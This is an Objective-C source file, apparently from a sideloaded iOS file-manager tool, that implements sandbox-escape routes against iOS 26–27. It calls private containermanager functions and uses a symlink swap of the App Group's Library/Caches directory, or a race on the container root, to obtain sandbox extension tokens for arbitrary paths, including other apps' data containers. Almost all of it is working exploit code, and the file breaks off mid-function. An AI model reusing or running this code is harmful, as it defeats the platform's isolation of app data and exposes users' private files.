#import "MTWQAccess.h"
#import "MTHotd0g.h"
#import "MTBuildFlags.h"
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <pthread.h>
#import <sys/stat.h>
#import <dirent.h>
#import <sys/file.h>
#import <sys/time.h>
#import <sys/param.h>
#import <sys/stdio.h>
#import <sys/sysctl.h>
#import <unistd.h>
#import <string.h>
#import <objc/message.h>
typedef void *xpc_object_t;
extern xpc_object_t xpc_string_create(const char *string);

typedef struct __SecTask *SecTaskRef;
extern SecTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(SecTaskRef task, CFStringRef entitlement, CFErrorRef *error);

BOOL MTWQGeodReady(void);
NSString *MTWQGeodSummary(void);
NSString *MTWQGeodProbe(void);
int64_t MTWQGeodToken(NSString *target);
static void MTWQGeodRelease(int64_t handle);

static NSString *gAppGroup = nil;
static BOOL gCheckedGroup = NO;
static NSString *gLastError = nil;
static NSMutableDictionary<NSString *, NSNumber *> *gGrants = nil;
static NSMutableArray<NSString *> *gGrantOrder = nil;
static NSRecursiveLock *gLock = nil;
static NSRecursiveLock *gAcquireLock = nil;

/// geod 句柄基址（0x4000000000）之上、进程内其它哨兵值
#define MTWQ_GEOD_BASE   0x4000000000LL
#define MTWQ_HOTDOG_HANDLE 0x6000000000LL   // hotd0g 授权是进程级、不可释放的哨兵句柄

#pragma mark - 路线偏好（自动 / 手动覆盖）

// 自动选择的默认优先级由系统版本决定：
//   iOS < 26        → 只有 hotd0g
//   iOS 26.x        → worse_query（alt flags 优先）→ geod → hotd0g
//   iOS 27.0–27.2   → geod → worse_query → hotd0g（27.0 的 token 接口常见被拒，geod 更稳）
//   iOS 27.3+（worse_query 已修）→ geod → hotd0g → 容器根竞态（最后手段）
// 特殊路径：/private/var/mobile/Library* 和 Media* 一律 hotd0g 优先
// （worse_query 给 mobile home 的 Library 发不出 token；换链期间系统清 Caches 会误伤媒体目录）。
typedef NS_ENUM(NSInteger, MTWQAccessRoute) {
    MTWQAccessRouteAuto = 0,
    MTWQAccessRoutePreferGeod = 1,
    MTWQAccessRoutePreferHotd0g = 2,
    MTWQAccessRouteWorseQueryOnly = 3,
};

static MTWQAccessRoute MTWQRoute(void) {
    NSInteger v = [NSUserDefaults.standardUserDefaults integerForKey:@"MTWQAccessRoute"];
    if (v < MTWQAccessRouteAuto || v > MTWQAccessRouteWorseQueryOnly) return MTWQAccessRouteAuto;
    return (MTWQAccessRoute)v;
}

static NSString *MTWQCanonical(NSString *path) {
    NSString *p = path.stringByStandardizingPath;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static NSString *MTWQGroup(void) {
    if (gCheckedGroup) return gAppGroup;
    gCheckedGroup = YES;
    SecTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return nil;
    CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("com.apple.security.application-groups"), NULL);
    if (value) {
        NSArray *groups = (__bridge_transfer NSArray *)value;
        for (id g in groups) {
            if (![g isKindOfClass:NSString.class]) continue;
            if ([NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:g].path.length) {
                gAppGroup = [g copy];
                break;
            }
        }
    }
    CFRelease(task);
    return gAppGroup;
}

static BOOL MTWQIsDir(NSString *p) {
    struct stat st;
    return p.length && lstat(p.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode);
}

static double MTWQNowUs(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (double)tv.tv_sec * 1000000.0 + (double)tv.tv_usec;
}

#pragma mark - containermanager 私有符号

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_u64_fn)(void *, uint64_t);
typedef void (*cq_set_ids_fn)(void *, xpc_object_t);
typedef void *(*cq_result_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_token_fn)(void *);
typedef int64_t (*ext_consume_fn)(const char *);
typedef int (*ext_release_fn)(int64_t);
typedef void (*cq_set_part_domain_fn)(void *, const char *);
typedef void (*cq_iterate_fn)(void *, bool (^)(void *));
typedef const char *(*co_get_path_fn)(void *);

typedef struct {
    void *mgr;
    cq_create_fn q_create;
    cq_set_u64_fn set_class;
    cq_set_ids_fn set_groups;
    cq_set_u64_fn set_flags;
    cq_set_u64_fn set_part;
    cq_result_fn single;
    cq_free_fn q_free;
    cq_token_fn tok;
    ext_consume_fn consume;
    ext_release_fn release;
    // geod（class 12 + partDomain 穿越）路线
    cq_set_ids_fn set_ids;
    cq_set_part_domain_fn set_part_domain;
    void *(*obj_copy)(void *);
    void (*obj_free)(void *);
    bool (*obj_activate)(void *, bool);
    const char *(*obj_path)(void *);
    // group 根路径反查（LiveContainer 时 NSFileManager 给的路径是替身）
    cq_iterate_fn iterate;
} MTWQAPI;

static MTWQAPI *MTWQLoad(void) {
    static MTWQAPI api;
    static BOOL ok = NO;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        api.mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!api.mgr) return;
        api.q_create   = (cq_create_fn)dlsym(api.mgr, "container_query_create");
        api.set_class  = (cq_set_u64_fn)dlsym(api.mgr, "container_query_set_class");
        api.set_groups = (cq_set_ids_fn)dlsym(api.mgr, "container_query_set_group_identifiers");
        api.set_flags  = (cq_set_u64_fn)dlsym(api.mgr, "container_query_operation_set_flags");
        api.set_part   = (cq_set_u64_fn)dlsym(api.mgr, "container_query_operation_set_part");
        api.single     = (cq_result_fn)dlsym(api.mgr, "container_query_get_single_result");
        api.q_free     = (cq_free_fn)dlsym(api.mgr, "container_query_free");
        api.tok        = (cq_token_fn)dlsym(api.mgr, "container_copy_sandbox_token");
        api.consume    = (ext_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        api.release    = (ext_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
        api.set_ids        = (cq_set_ids_fn)dlsym(api.mgr, "container_query_set_identifiers");
        api.set_part_domain= (cq_set_part_domain_fn)dlsym(api.mgr, "container_query_operation_set_part_domain");
        api.obj_copy       = dlsym(api.mgr, "container_object_copy");
        api.obj_free       = dlsym(api.mgr, "container_object_free");
        api.obj_activate   = dlsym(api.mgr, "container_object_sandbox_extension_activate");
        api.obj_path       = dlsym(api.mgr, "container_object_get_path");
        api.iterate        = (cq_iterate_fn)dlsym(api.mgr, "container_query_iterate_results_sync");
        ok = api.q_create && api.set_class && api.set_groups && api.set_flags && api.set_part &&
             api.single && api.q_free && api.tok && api.consume;
    });
    return ok ? &api : NULL;
}

static BOOL MTWQLib(void) { return MTWQLoad() != NULL; }

void MTWQSetRoute(NSInteger route) {
    if (route < MTWQAccessRouteAuto || route > MTWQAccessRouteWorseQueryOnly) route = MTWQAccessRouteAuto;
    [NSUserDefaults.standardUserDefaults setInteger:route forKey:@"MTWQAccessRoute"];
    // 旧路线拿到的授权不能代表新路线：全部释放
    [gLock lock];
    for (NSNumber *h in gGrants.allValues) {
        int64_t v = h.longLongValue;
        if (v >= MTWQ_GEOD_BASE && v < MTWQ_HOTDOG_HANDLE) MTWQGeodRelease(v);
        else if (v > 0 && v < MTWQ_GEOD_BASE) {
            MTWQAPI *api = MTWQLoad();
            if (api && api->release) api->release(v);
        }
    }
    [gGrants removeAllObjects];
    [gGrantOrder removeAllObjects];
    [gLock unlock];
}

#pragma mark - worse_query 可用性（iOS 26 才有；27.3 beta 2 起被修）

// WQFiles 0.9.95 同款判定：Apple 在 iOS 27.3 beta 2（build 24C5049d）修掉了 worse_query。
// `build` 是 kern.osversion（如 "24C5049d"）：24C5xxx 里 <5049 的 beta 还能用，其余全被修。
static BOOL MTWQWorseQueryPatchedBuild(NSString *build) {
    const char *s = build.UTF8String;
    if (!s) return NO;
    int major = 0, number = 0, digits = 0;
    while (*s >= '0' && *s <= '9') { major = major * 10 + (*s++ - '0'); digits++; }
    if (!digits || *s < 'A' || *s > 'Z') return NO;
    char train = *s++;
    digits = 0;
    while (*s >= '0' && *s <= '9' && digits < 6) { number = number * 10 + (*s++ - '0'); digits++; }
    if (!digits) return NO;
    if (major != 24) return major > 24;
    if (train != 'C') return train > 'C';
    return !(number >= 5000 && number < 5049);
}

static BOOL MTWQWorseQuerySupportedOS(void) {
    NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
    if (v.majorVersion < 26) return NO;
    char build[32] = {0};
    size_t len = sizeof(build) - 1;
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) return NO;
    return !MTWQWorseQueryPatchedBuild(@(build));
}

static BOOL MTWQWorseQueryAvailable(void) {
    return MTWQWorseQuerySupportedOS() && MTWQGroup() != nil && MTWQLib();
}

BOOL MTWQAvailable(void) {
    if (MTHotdAvailable()) return YES;      // hotd0g：iOS 15.0–27.x，含 worse_query 被修的环境
    if (MTWQWorseQuerySupportedOS() && MTWQGroup() && MTWQLib()) return YES;
    if (MTWQGeodReady()) return YES;
    if (NSProcessInfo.processInfo.operatingSystemVersion.majorVersion < 26) {
        gLastError = @"iOS 26 以下没有 worse_query，hotd0g 也连不上";
        return NO;
    }
    if (!MTWQLib()) { gLastError = @"没有 libsystem_containermanager"; return NO; }
    if (MTWQWorseQuerySupportedOS() && !MTWQGroup()) {
        gLastError = @"缺少 App Group（需 AltStore/SideStore 签名），且 geod 路线不可用";
    } else if (!MTWQWorseQuerySupportedOS()) {
        gLastError = @"worse_query 已被系统修复，geod 与 hotd0g 都不可用";
    }
    return NO;
}

NSString *MTWQProbeSummary(void);

/// iOS 27.3+：容器的 part 路径走 canonical URL，旧的 Library/Caches 软链不再生效，
/// 只保留「查询进行中把 App Group 容器根换成指向目标的软链」这一竞态当最后手段。
static BOOL MTWQNeedsRace(void) {
    NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
    return v.majorVersion > 27 || (v.majorVersion == 27 && v.minorVersion >= 3);
}

NSString *MTWQStatusText(void) {
    NSMutableArray<NSString *> *parts = [NSMutableArray array];
    [parts addObject:MTHotdStatusText()];

    NSOperatingSystemVersion m = NSProcessInfo.processInfo.operatingSystemVersion;
    if (m.majorVersion < 26) {
        [parts addObject:@"worse_query 仅 iOS 26/27 有效"];
    } else if (!MTWQLib()) {
        [parts addObject:@"worse_query 缺 libsystem_containermanager"];
    } else if (!MTWQWorseQuerySupportedOS()) {
        [parts addObject:[NSString stringWithFormat:@"worse_query：已被系统修复（iOS %ld.%ld.%ld），改走 geod / hotd0g / 竞态",
                          (long)m.majorVersion, (long)m.minorVersion, (long)m.patchVersion]];
    } else if (!MTWQGroup()) {
        [parts addObject:@"worse_query 缺少 App Group（需 AltStore / SideStore 这类会建 App Group 的工具签名）"];
    } else {
        NSString *tail = gLastError.length ? gLastError : @"可用";
        [parts addObject:[NSString stringWithFormat:@"worse_query：%@（iOS %ld.%ld.%ld / %@ / group %@）",
                          tail, (long)m.majorVersion, (long)m.minorVersion, (long)m.patchVersion,
                          MTWQNeedsRace() ? @"竞态路线" : @"旧软链路线", MTWQGroup()]];
        [parts addObject:MTWQProbeSummary()];
    }
    [parts addObject:MTWQGeodSummary()];
    NSArray<NSString *> *names = @[ @"自动", @"geod 优先", @"hotd0g 优先", @"仅 worse_query" ];
    NSInteger r = MTWQRoute();
    if (r < 0 || r >= (NSInteger)names.count) r = 0;
    NSString *order = m.majorVersion < 26 ? @"hotd0g"
                    : MTWQWorseQuerySupportedOS() ? (m.majorVersion == 26 ? @"worse_query → geod → hotd0g"
                                                                         : @"geod → worse_query → hotd0g")
                    : @"geod → hotd0g → 竞态";
    [parts addObject:[NSString stringWithFormat:@"路线：%@%@", names[r],
                      r == 0 ? [NSString stringWithFormat:@"（iOS %ld：%@）", (long)m.majorVersion, order] : @""]];
    return [parts componentsJoinedByString:@"\n"];
}

#pragma mark - 探针

static int64_t MTWQLegacyTokenEx(NSString *group, NSString *target, BOOL altFlags, NSString **covered);
static NSString *MTWQGroupRoot(NSString *group);

NSString *MTWQProbeSummary(void) {
    NSString *g = MTWQGroup();
    if (!g) return @"probe: 没有 App Group";
    if (!MTWQWorseQuerySupportedOS()) return @"probe: worse_query 已被修（跳过自检）";
    NSString *root = MTWQGroupRoot(g);
    if (!root.length) return @"probe: group 容器路径取不到";
    if (MTWQNeedsRace()) {
        return [NSString stringWithFormat:@"probe: iOS 27.3+ 用竞态路线，容器 %@", root];
    }
    int64_t self = MTWQLegacyTokenEx(g, root, NO, NULL);
    int64_t a = MTWQLegacyTokenEx(g, @"/var/mobile/Containers/Data/Application", YES, NULL);
    int64_t b = MTWQLegacyTokenEx(g, @"/var/mobile/Containers/Data/Application", NO, NULL);
    return [NSString stringWithFormat:@"probe self=%lld A=%lld B=%lld（-5 查询被拒 / -6 token 被拒 / 正数成功）",
            self, a, b];
}

#pragma mark - App Group 根路径反查（LiveContainer 下 NSFileManager 给的是替身，WQFiles #65）

static const uint64_t kMTWQTokenFlagsStandard   = 0x0000008000000000ULL;
static const uint64_t kMTWQTokenFlagsAlt        = 0x0000000800000000ULL;
static const uint64_t kMTWQTokenFlagsIncludePath = 0x0000008100000000ULL;
static const uint64_t kMTWQTokenFlagsRootSwap   = 0x000000A300000000ULL;

// 只问不消费：token 最后一个分号字段是它覆盖的路径（…/AppGroup/<UUID>/Library/Caches）
static int64_t MTWQTokenCovered(NSString *group, uint64_t flags, NSString **covered) {
    if (covered) *covered = nil;
    MTWQAPI *api = MTWQLoad();
    if (!api) return -2;
    void *query = api->q_create();
    if (!query) return -3;
    char *token = NULL;
    @try {
        api->set_class(query, 7);
        api->set_groups(query, xpc_string_create(group.UTF8String));
        api->set_part(query, 3);
        api->set_flags(query, flags);
        void *result = api->single(query);
        token = result ? api->tok(result) : NULL;
        if (token && covered) {
            NSString *text = @(token) ?: @"";
            NSRange last = [text rangeOfString:@";" options:NSBackwardsSearch];
            if (last.location != NSNotFound) *covered = [text substringFromIndex:NSMaxRange(last)];
        }
        return token ? 0 : (result ? -6 : -5);
    } @finally {
        if (token) free(token);
        api->q_free(query);
    }
}

// containermanagerd 口中的 group 路径（class 7 iterate）
static NSString *MTWQCMGroupPath(NSString *group) {
    MTWQAPI *api = MTWQLoad();
    if (!api || !api->iterate) return nil;
    __block NSString *found = nil;
    @try {
        void *query = api->q_create();
        if (!query) return nil;
        api->set_class(query, 7);
        api->set_groups(query, xpc_string_create(group.UTF8String));
        api->iterate(query, ^bool(void *object) {
            const char *p = object ? api->obj_path(object) : NULL;
            if (p && p[0]) { found = @(p); return false; }
            return true;
        });
        api->q_free(query);
    } @catch (NSException *e) { found = nil; }
    return found.length ? found : nil;
}

static NSString *MTWQGroupRoot(NSString *group) {
    if (!group.length) return nil;
    static NSMutableDictionary<NSString *, NSString *> *roots;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ roots = [NSMutableDictionary new]; });
    @synchronized (roots) {
        if (roots[group]) return roots[group];
    }
    NSString *path = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group].path;
    NSString *root = nil;
    if (NSProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 26) {
        NSString *covered = nil;
        for (int alt = 0; alt < 2 && !root; alt++) {
            if (MTWQTokenCovered(group, alt ? kMTWQTokenFlagsAlt : kMTWQTokenFlagsStandard, &covered) == 0) {
                NSString *p = covered.length ? MTWQCanonical(covered) : nil;
                if ([p hasSuffix:@"/Library/Caches"])
                    root = [p substringToIndex:p.length - @"/Library/Caches".length];
                if (root && !MTWQIsDir(root)) root = nil;
            }
        }
    }
    if (!root.length) {
        NSString *managed = MTWQCanonical(MTWQCMGroupPath(group) ?: @"");
        if (MTWQIsDir(managed)) root = managed;
    }
    if (!root.length && MTWQIsDir(path)) root = MTWQCanonical(path);
    if (root.length) @synchronized (roots) { roots[group] = root; }
    return root;
}

#pragma mark - Caches 换链安全（WQFiles WQAccessSafety 的移植版）

// 换链中断会留下「Library/Caches 是软链」或「Caches 被移走」的状态；用 durable marker
// 记录原 Caches 的 inode 与链目标，下次进入时先恢复。所有 rename 用 renameatx_np(RENAME_EXCL)。

static const char *const kMTWQSwapMarker = ".mt-wq-caches-swap.plist";
static const char *const kMTWQSwapMarkerTmp = ".mt-wq-caches-swap.plist.tmp";
static const char *const kMTWQSwapSaved = ".mt-wq-caches-preserved";
static const char *const kMTWQLockName = ".mt-wq-caches-lock";

// 只接受普通文件；绝不在验证类型前带 O_TRUNC
static int MTWQOpenRegularAt(int parent, const char *name, int flags, mode_t mode) {
    if (flags & O_TRUNC) { errno = EINVAL; return -1; }
    struct stat entry;
    if (fstatat(parent, name, &entry, AT_SYMLINK_NOFOLLOW) == 0) {
        if (!S_ISREG(entry.st_mode)) { errno = EINVAL; return -1; }
    } else if (errno != ENOENT || !(flags & O_CREAT)) return -1;
    int fd = openat(parent, name, flags | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC, mode);
    if (fd < 0) return -1;
    struct stat st = {0};
    if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode)) {
        int err = !S_ISREG(st.st_mode) ? EINVAL : errno;
        close(fd); errno = err; return -1;
    }
    return fd;
}

static BOOL MTWQWriteAll(int fd, NSData *data) {
    const uint8_t *bytes = data.bytes;
    size_t done = 0;
    while (done < data.length) {
        ssize_t n = write(fd, bytes + done, data.length - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { if (n == 0) errno = EIO; return NO; }
        done += (size_t)n;
    }
    return fsync(fd) == 0;
}

static BOOL MTWQSameObject(const struct stat *a, const struct stat *b) {
    return a->st_dev == b->st_dev && a->st_ino == b->st_ino;
}

// 无效 marker 只有在「Caches 是真目录、没有 preserved 目录」时才能安全丢弃；否则失败关闭
static BOOL MTWQSwapInvalidMarkerDiscardable(int library) {
    struct stat saved, caches;
    if (fstatat(library, kMTWQSwapSaved, &saved, AT_SYMLINK_NOFOLLOW) == 0) { errno = EEXIST; return NO; }
    if (errno != ENOENT) return NO;
    if (fstatat(library, "Caches", &caches, AT_SYMLINK_NOFOLLOW) != 0) return NO;
    if (!S_ISDIR(caches.st_mode)) { errno = EINVAL; return NO; }
    if (unlinkat(library, kMTWQSwapMarker, 0) != 0) return NO;
    return fsync(library) == 0;
}

// 恢复上一次可能被打断的换链；幂等
static BOOL MTWQSwapRecover(int library) {
    int marker = MTWQOpenRegularAt(library, kMTWQSwapMarker, O_RDONLY, 0);
    if (marker < 0) {
        if (errno != ENOENT) return NO;
        struct stat saved;
        if (fstatat(library, kMTWQSwapSaved, &saved, AT_SYMLINK_NOFOLLOW) == 0) { errno = EEXIST; return NO; }
        return errno == ENOENT;
    }
    struct stat ms;
    if (fstat(marker, &ms) != 0 || ms.st_size <= 0 || ms.st_size > 65536) {
        close(marker);
        errno = EINVAL;
        return MTWQSwapInvalidMarkerDiscardable(library);
    }
    NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)ms.st_size];
    size_t done = 0;
    while (done < data.length) {
        ssize_t n = read(marker, (uint8_t *)data.mutableBytes + done, data.length - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { close(marker); errno = EIO; return MTWQSwapInvalidMarkerDiscardable(library); }
        done += (size_t)n;
    }
    close(marker);
    id record = [NSPropertyListSerialization propertyListWithData:data options:0 format:NULL error:nil];
    if (![record isKindOfClass:NSDictionary.class] || ![record[@"Format"] isEqual:@1] ||
        ![record[@"Device"] isKindOfClass:NSNumber.class] || ![record[@"Inode"] isKindOfClass:NSNumber.class] ||
        ![record[@"Target"] isKindOfClass:NSString.class]) {
        errno = EINVAL;
        return MTWQSwapInvalidMarkerDiscardable(library);
    }
    struct stat expected = {0}, current = {0}, saved = {0};
    expected.st_dev = [record[@"Device"] intValue];
    expected.st_ino = [record[@"Inode"] unsignedLongLongValue];
    BOOL savedExists = fstatat(library, kMTWQSwapSaved, &saved, AT_SYMLINK_NOFOLLOW) == 0;
    if (!savedExists && errno != ENOENT) return NO;
    if (savedExists && (!S_ISDIR(saved.st_mode) || !MTWQSameObject(&saved, &expected))) { errno = EINVAL; return NO; }
    BOOL cachesExists = fstatat(library, "Caches", &current, AT_SYMLINK_NOFOLLOW) == 0;
    if (!cachesExists && errno != ENOENT) return NO;
    if (savedExists) {
        if (cachesExists) {
            char link[65536];
            ssize_t n = S_ISLNK(current.st_mode) ? readlinkat(library, "Caches", link, sizeof(link) - 1) : -1;
            if (n < 0) { errno = EEXIST; return NO; }
            link[n] = 0;
            NSString *recorded = record[@"Target"];
            BOOL ours = [recorded isEqualToString:[NSString stringWithUTF8String:link] ?: @""] ||
                        (recorded.length && strcmp(link, recorded.fileSystemRepresentation) == 0);
            if (!ours) { errno = EEXIST; return NO; }   // 别的 worse_query App 共享 group 留下的链：不碰
            if (unlinkat(library, "Caches", 0) != 0) return NO;
        }
        if (renameatx_np(library, kMTWQSwapSaved, library, "Caches", RENAME_EXCL) != 0) return NO;
    } else if (!cachesExists || !S_ISDIR(current.st_mode) || !MTWQSameObject(&current, &expected)) {
        errno = EINVAL; return NO;
    }
    return unlinkat(library, kMTWQSwapMarker, 0) == 0;
}

// 主动修复（别的 App 共享 group 留下软链 / 上次换链中断）：任何挡路的东西改名挪开，绝不删除
static BOOL MTWQSwapReset(int library) {
    unlinkat(library, kMTWQSwapMarkerTmp, 0);
    NSString *(^aside)(void) = ^NSString *{ return [@".mt-wq-caches-reset-" stringByAppendingString:NSUUID.UUID.UUIDString]; };
    struct stat st;
    if (fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) == 0) {
        if (S_ISLNK(st.st_mode)) {
            if (unlinkat(library, "Caches", 0) != 0) return NO;
        } else if (!S_ISDIR(st.st_mode)) {
            NSString *name = aside();
            if (renameatx_np(library, "Caches", library, name.fileSystemRepresentation, RENAME_EXCL) != 0) return NO;
        }
    } else if (errno != ENOENT) return NO;
    if (fstatat(library, kMTWQSwapSaved, &st, AT_SYMLINK_NOFOLLOW) == 0) {
        BOOL cachesFree = fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0 && errno == ENOENT;
        if (cachesFree) {
            if (renameatx_np(library, kMTWQSwapSaved, library, "Caches", RENAME_EXCL) != 0) return NO;
        } else {
            NSString *name = aside();
            if (renameatx_np(library, kMTWQSwapSaved, library, name.fileSystemRepresentation, RENAME_EXCL) != 0) return NO;
        }
    } else if (errno != ENOENT) return NO;
    unlinkat(library, kMTWQSwapMarker, 0);
    if (fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) {
        if (errno != ENOENT || mkdirat(library, "Caches", 0755) != 0) return NO;
    } else if (!S_ISDIR(st.st_mode)) { errno = EINVAL; return NO; }
    return fsync(library) == 0;
}

static BOOL MTWQSwapBegin(int library, NSString *target) {
    if (!MTWQSwapRecover(library)) return NO;
    struct stat st;
    if (fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) {
        if (errno != ENOENT || mkdirat(library, "Caches", 0755) != 0 ||
            fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) return NO;
    }
    if (!S_ISDIR(st.st_mode)) { errno = EINVAL; return NO; }
    NSDictionary *record = @{ @"Format": @1, @"Device": @(st.st_dev), @"Inode": @(st.st_ino), @"Target": target };
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:record format:NSPropertyListBinaryFormat_v1_0 options:0 error:nil];
    if (!data) { errno = EINVAL; return NO; }
    unlinkat(library, kMTWQSwapMarkerTmp, 0);
    int marker = MTWQOpenRegularAt(library, kMTWQSwapMarkerTmp, O_WRONLY | O_CREAT | O_EXCL, 0600);
    if (marker < 0) return NO;
    BOOL durable = MTWQWriteAll(marker, data);
    if (close(marker) != 0) durable = NO;
    if (!durable) { unlinkat(library, kMTWQSwapMarkerTmp, 0); return NO; }
    if (renameatx_np(library, kMTWQSwapMarkerTmp, library, kMTWQSwapMarker, RENAME_EXCL) != 0) {
        unlinkat(library, kMTWQSwapMarkerTmp, 0);
        return NO;
    }
    if (renameatx_np(library, "Caches", library, kMTWQSwapSaved, RENAME_EXCL) != 0) return NO;
    return symlinkat(target.fileSystemRepresentation, library, "Caches") == 0;
}

#pragma mark - 旧路线（iOS ≤ 27.2）：换掉 App Group 的 Library/Caches 再查 part 3

static int64_t MTWQLegacyTokenEx(NSString *group, NSString *target, BOOL altFlags, NSString **covered) {
    if (covered) *covered = nil;
    MTWQAPI *api = MTWQLoad();
    if (!api) return -2;

    NSFileManager *fm = NSFileManager.defaultManager;
    NSString *root = MTWQGroupRoot(group);
    if (!root.length) return -1;
    NSString *library = [root stringByAppendingPathComponent:@"Library"];
    [fm createDirectoryAtPath:library withIntermediateDirectories:YES attributes:nil error:nil];

    int libraryFD = open(library.fileSystemRepresentation, O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC);
    if (libraryFD < 0) { gLastError = @"打不开 App Group 的 Library"; return -4; }
    int lockFD = MTWQOpenRegularAt(libraryFD, kMTWQLockName, O_RDWR | O_CREAT, 0600);
    if (lockFD < 0 || flock(lockFD, LOCK_EX | LOCK_NB) != 0) {
        BOOL malformed = lockFD < 0 && (errno == EINVAL || errno == ELOOP || errno == EISDIR);
        if (lockFD >= 0) close(lockFD);
        close(libraryFD);
        if (malformed) gLastError = @"App Group 的换链锁不是普通文件";
        else gLastError = @"换链锁被占用（另一个进程在查询）";
        return malformed ? -5 : -4;
    }

    NSString *linkTarget = MTWQIsDir(target) ? MTWQCanonical(target)
                                             : MTWQCanonical(target.stringByDeletingLastPathComponent);
    int64_t handle = -6;
    BOOL swapped = NO;
    @try {
        if (!MTWQSwapBegin(libraryFD, linkTarget)) {
            // Library/Caches 不在能开始查询的状态（共享 group 的别的 App 留了软链等）。
            // 主动修复一次（只挪开挡路的东西，不删任何内容），每分钟最多一次，然后重试。
            static double lastRepair = 0;
            double now = MTWQNowUs() / 1e6;
            if (now - lastRepair > 60) {
                lastRepair = now;
                if (MTWQSwapReset(libraryFD) && MTWQSwapBegin(libraryFD, linkTarget)) swapped = YES;
            }
            if (!swapped) {
                gLastError = @"App Group 的 Library/Caches 无法开始查询（共享 group 冲突？）";
                handle = -5;
            }
        } else {
            swapped = YES;
        }
        if (swapped) {
            void *query = api->q_create();
            if (query) {
                char *token = NULL;
                api->set_class(query, 7);                                  // 7 = App Group 容器
                api->set_groups(query, xpc_string_create(group.UTF8String));
                api->set_part(query, 3);                                   // 3 = Library/Caches
                api->set_flags(query, altFlags ? kMTWQTokenFlagsAlt : kMTWQTokenFlagsStandard);
                void *result = api->single(query);
                if (!result) gLastError = @"查询没有结果（daemon 不给这个容器，系统可能已修）";
                if (result) token = api->tok(result);
                if (token) {
                    if (covered) {
                        NSString *text = @(token) ?: @"";
                        NSRange last = [text rangeOfString:@";" options:NSBackwardsSearch];
                        if (last.location != NSNotFound) *covered = [text substringFromIndex:NSMaxRange(last)];
                    }
                    int64_t h = api->consume(token);
                    handle = h;
                    if (h < 0) gLastError = @"沙盒扩展被拒绝（token 无法消费）";
                    free(token);
                } else if (result) {
                    gLastError = @"查询有结果但 token 为空（token 接口被拒，系统可能已修）";
                }
                if (!token) handle = result ? -6 : -5;
                api->q_free(query);
            }
        }
    } @catch (NSException *ex) {
        gLastError = ex.reason ?: @"worse_query 查询异常";
        handle = -7;
    } @finally {
        if (!MTWQSwapRecover(libraryFD) && handle >= 0) {
            // 恢复失败=换链状态不可信：释放刚拿的句柄，宁可这次失败也不留隐患
            if (api->release) api->release(handle);
            handle = -8;
            gLastError = @"换链恢复失败，已回滚本次授权";
        }
        close(lockFD);
        close(libraryFD);
    }
    return handle;
}

#pragma mark - 新路线（iOS 27.3+）：容器根竞态（最后手段）

static volatile int gRaceGo = 0;
static volatile double gRaceStart = 0;
static char *gRaceToken = NULL;
static NSString *gRaceGroup = nil;

static void *MTWQRaceThread(void *arg) {
    @autoreleasepool {
        MTWQAPI *api = MTWQLoad();
        if (!api) return NULL;
        void *query = api->q_create();
        if (!query) return NULL;
        api->set_class(query, 7);
        api->set_groups(query, xpc_string_create(gRaceGroup.UTF8String));
        api->set_part(query, 3);
        api->set_flags(query, kMTWQTokenFlagsRootSwap);
        __sync_synchronize();
        gRaceStart = MTWQNowUs();
        gRaceGo = 1;
        void *result = api->single(query);
        if (result) {
            char *token = api->tok(result);
            if (token) gRaceToken = token;
        }
        api->q_free(query);
    }
    return NULL;
}

/// 27.3+ 拿一个路径的 token：查询线程在跑的时候，把 App Group 容器根临时换成指向 target 的软链，
/// daemon 在编码 part 路径时解析到的就是 target，于是发出来的 scope 覆盖 target。
static int64_t MTWQRaceToken(NSString *group, NSString *target) {
    MTWQAPI *api = MTWQLoad();
    if (!api) return -2;
    NSString *container = MTWQGroupRoot(group);
    if (!container.length) return -1;
    NSString *parent = container.stringByDeletingLastPathComponent;
    NSString *backup = [parent stringByAppendingPathComponent:[NSString stringWithFormat:@".mt_swap_%d", getpid()]];
    NSString *grant = MTWQCanonical(target);
    if (!MTWQIsDir(grant)) grant = MTWQCanonical(target.stringByDeletingLastPathComponent);

    // 上次崩溃留下的软链先修回来
    struct stat st;
    if (lstat(container.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        if (lstat(backup.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode)) {
            unlink(container.fileSystemRepresentation);
            rename(backup.fileSystemRepresentation, container.fileSystemRepresentation);
        } else {
            unlink(container.fileSystemRepresentation);
            mkdir(container.fileSystemRepresentation, 0755);
        }
    }
    if (lstat(backup.fileSystemRepresentation, &st) == 0) {
        if (S_ISDIR(st.st_mode)) {
            // 残留的备份：容器要是空的就还原回去
            NSArray *inside = [NSFileManager.defaultManager contentsOfDirectoryAtPath:container error:nil];
